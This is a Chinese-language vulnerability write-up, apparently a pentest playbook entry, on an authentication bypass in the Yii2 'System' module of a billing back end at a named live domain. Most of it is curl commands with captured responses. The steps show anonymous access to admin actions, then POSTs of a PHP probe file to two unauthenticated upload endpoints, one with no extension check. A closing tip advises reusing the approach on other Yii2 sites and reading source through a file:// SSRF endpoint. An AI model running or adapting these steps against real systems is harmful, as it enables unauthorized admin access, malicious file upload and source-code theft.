# 9Bill（Yii2）System 模块 beforeAction 硬编码 `return true`：通道/国家管理 + 两个上传接口零会话匿名可达

## 根因（一句话）

`modules/System/controllers/ChannelController.php` 与 `CountryController.php` 各自覆写了
`beforeAction($action)` 并**直接 `return true`**，既没有 `AccessControl` / `behaviors()`，
父类 `app\base\BaseController` 也没有 `beforeAction` / `isGuest` 逻辑。
于是 System 模块的全部 action 绕过了全站登录闸门，匿名即可进入业务代码。

```php
// modules/System/controllers/ChannelController.php 第 33-36 行
public function beforeAction($action){ return true; }

// modules/System/controllers/CountryController.php 第 17-20 行
public function beforeAction($action){ return true; }
```

grep 两个控制器：无 `AccessControl`、无 `behaviors()`；父类 BaseController 仅有常量与工具方法。
同站 `/index/index` 仍正常 302 到外部域，说明**不是全站失守，而是 System 模块被单独覆写敞开**。

## 适用面 / 指纹

- Yii2 后台（`Server: Apache/... PHP/5.6.40`，`YII_DEBUG=true` → 异常页回显绝对路径与栈帧）。
- URL 形如 `/System/<controller>/<action>`，控制器目录 `modules/System/controllers/`。
- 判据核心不是「页面能打开」，而是**500 正文里出现控制器内部的表名与栈帧**——
  被鉴权挡住时应该 302 到登录页，不会执行到 SQL。

## 前置条件

- 公网直连即可：零账号、零 Cookie、零 token、零 Authorization。
- `curl -sS -k --http1.1 --noproxy '*'`（该站 HTTP/2 有 `PROTOCOL_ERROR`；走 mitm 代理会改写/打断 → 假阴性）。
- 串行，间隔 ≥2s；本条目只做只读探测与**一次**写 sink 探针，不批量。

## 复现步骤

### 步骤 1：证明匿名进入 actionIndex（Channel）

```bash
T='https://9-bill.com'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sS -k --http1.1 --noproxy '*' -A "$UA" -D ch.hdr -o ch.out \
  -w '[%{http_code} %{size_download}B]\n' "$T/System/channel/index"
```

实测：`500 / 66788B`，正文原文——

```
SQLSTATE[42S02]: Base table or view not found: 1146 Table '9bill.op_channel' doesn't exist
The SQL being executed was: SELECT * FROM `op_channel`
ChannelController::actionIndex()
```

**判据**：若存在登录闸门，应 `302 → /index/login` 或 `302 → 外部域`；
实际抛出的是**控制器内部**的 Database Exception，且栈帧写明 `ChannelController::actionIndex()`
⇒ 请求已穿过鉴权层，进入业务代码。

### 步骤 2：同型复现（Country）

```bash
curl -sS -k --http1.1 --noproxy '*' -A "$UA" -o co.out -w '[%{http_code} %{size_download}B]\n' \
  "$T/System/country/index"
# → 500 / 67182B，SQLSTATE[42S02] ... Table '9bill.op_country' doesn't exist
```

### 步骤 3：阴性对照（证明是模块级敞开，不是全站无鉴权）

```bash
curl -sS -k --http1.1 --noproxy '*' -A "$UA" -D - -o /dev/null "$T/index/index"
# → 302 Found / Content-Length: 0 / Location: https://www.baidu.com/
```

⇒ 后台主框架 IndexController 仍有闸门，只有 System 模块被 `return true` 敞开。

### 步骤 4：匿名直达写盘 sink（第二条高危延伸）

**上传点 A：`POST /System/channel/upload`**

```bash
curl -sS -k --http1.1 --noproxy '*' -A "$UA" -o up1.out -w '[%{http_code} %{size_download}B]\n' \
  -F 'file=@probe.xls;filename=zz_probe.php.xls;type=application/vnd.ms-excel' \
  -F 'UploadForm=1' \
  "$T/System/channel/upload"
```

实测：`500 / 59652B`，正文——

```
move_uploaded_file(/var/www/html/9-bill/upload/excel/channel/zz_probe.php.xls):
failed to open stream: No such file or directory
```

**上传点 B：`POST /System/country/upload-country`**（无扩展名白名单）

```bash
printf '<?php echo "MD5=".md5("ARTEX_PROBE"); ?>' > zz.php
curl -sS -k --http1.1 --noproxy '*' -A "$UA" -o up2.out -w '[%{http_code} %{size_download}B]\n' \
  -F 'UploadCountryForm[countryFile]=;filename=' \
  -F 'UploadCountryForm[countryFile]=@zz.php;filename=zz.php;type=application/octet-stream' \
  "$T/System/country/upload-country"
```

实测：`500 / 61985B`，正文——

```
move_uploaded_file(/var/www/html/9-bill\upload\excel\countryData\zz.php):
failed to open stream: Permission denied
UploadedFile::saveAs → move_uploaded_file($this->tempName, $file)
```

关键结论：
- `move_uploaded_file(...)` 被**真实调用**，说明匿名请求已走到写盘 sink，只剩「目录不存在 / 不可写」这一层运维偶然因素；
- 上传点 B **没有任何扩展名白名单**，`filename=zz.php` 被原样拼进目标路径；
- 落盘路径 `/var/www/html/9-bill/upload/...` 位于 `DOCUMENT_ROOT(/var/www/html/9-bill/web)` **之外**，
  即使写成功也不能直接以 URL 访问执行（这是本部署未能升级为 RCE 的原因之一）。

## 影响界定（不夸大）

已成立：
1. System 模块的通道 / 国家 / 市场区域管理 action（`actionIndex`、`actionDel`、`actionAddMarket`、`actionDelCountry`、`actionUpload`、`actionUploadCountry` 等）**全部匿名可达**；
2. 不依赖后台会话、不依赖任何口令参数、**不受 LOGIN_IP 白名单约束**（白名单检查在正常的登录中间件里，被 `return true` 跳过）；
3. 两个上传接口匿名可触达写盘函数，其中 country 点无扩展名校验；
4. YII_DEBUG 打开时，附带泄露绝对路径 `/var/www/html/9-bill`、vendor 路径与源码片段。

未成立：
- 本部署多数 action 因表缺失（`op_channel` / `op_country` / `op_business`）500；
- 写盘因目录不存在 / 不可写失败；
- **未取得实际写入、未取得命令执行**。

⇒ 定 **high**：鉴权缺失本身真实且可打；但不到 critical（没有落地写入/执行证据）。
在有完整库表的同类部署上，等价于「匿名增删改后台配置 + 匿名上传」。

## 失败 / 假阴性排查

1. **302 到登录页 / 302 到外部域** → 该部署的 beforeAction 没被覆写（版本差异），本条不成立。
2. **500 但正文是统一兜底页、无具体表名/栈帧** → 不能证明进到了业务代码，换 action 或换控制器再试。
3. **`/index/index` 也是 500** → 是全站鉴权失效而非模块覆写，定性要改写。
4. **curl 报 `PROTOCOL_ERROR`** → 强制 `--http1.1`。
5. **全部请求超时 / 空响应** → 走了 mitm 代理，改 `--noproxy '*'`。
6. **YII_DEBUG 关闭** → 500 页不再回显表名与栈帧，改用响应体积差与状态码差判定（被拦应是 302）。

## 证伪条件

- 若同一 URL 无 Cookie 返回 `302 → /index/login` 或 `302 → www.baidu.com` → 鉴权缺失不成立；
- 若 500 是统一兜底页、正文无 `ChannelController::actionIndex()` 之类栈帧 → 不能证明进入业务代码；
- 若 `GET /index/index` 无 Cookie 也 500 → 属全站鉴权失效，而非 System 模块覆写。

## 源码获取途径（同站附带面）

本条的根因是通过同站 `/api/getwebcode` 的 `file://` 任意文件读取确认的——
该 action 同样在 `beforeAction` 里 `return true`，零鉴权可读控制器源码。
详见 Yii2 /api/getwebcode SSRF 条目（硬编码签名盐 + file:// / http:// / gopher 全回显）。
**复用提示**：遇到 Yii2 站先看 `/api/<action>` 是否也覆写了 beforeAction，顺手就能把源码读下来定位其它模块的鉴权实现。